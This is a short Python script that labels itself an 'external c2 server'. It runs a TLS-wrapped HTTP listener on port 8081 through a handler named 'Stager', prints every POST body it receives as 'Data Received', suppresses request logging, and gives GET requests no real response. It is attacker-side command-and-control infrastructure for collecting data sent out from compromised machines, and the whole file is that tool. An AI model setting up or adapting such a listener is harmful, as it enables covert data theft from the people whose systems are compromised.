#!/usr/bin/python3

import threading
from datetime import datetime
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

LHOST = "0.0.0.0"
LPORT = 8081

class Stager(BaseHTTPRequestHandler):
    def _set_headers(self):
        self.send_response(200)
        self.send_header("Content-type", "text/html")
        self.end_headers()

    def _html(self, message):
        return "404 Not Found"

    def do_GET(self):
        return "404 Not Found"

    def do_POST(self):
        postData = ((self.rfile.read(int(self.headers['content-length']))).decode('utf-8'))
        print("[+] Data Received:", postData)
        return "200 OK"

    def log_message(self, format, *args):
        return

def main():
    if (len(sys.argv) < 3):
        print("Usage:", sys.argv[0], "<certfile> <keyfile>")
        return
    currtime = (datetime.now()).strftime("%d/%m/%Y %H:%M:%S")
    print(f"[+] {currtime} Starting external c2 server on {LHOST}:{LPORT}")
    server = HTTPServer((LHOST, LPORT), Stager)
    server.socket = ssl.wrap_socket(server.socket, certfile=sys.argv[1], keyfile=sys.argv[2], server_side=True)
    thread = threading.Thread(None, server.serve_forever)
    thread.daemon = True
    thread.start()
    thread.join()

if __name__ == "__main__":
    main()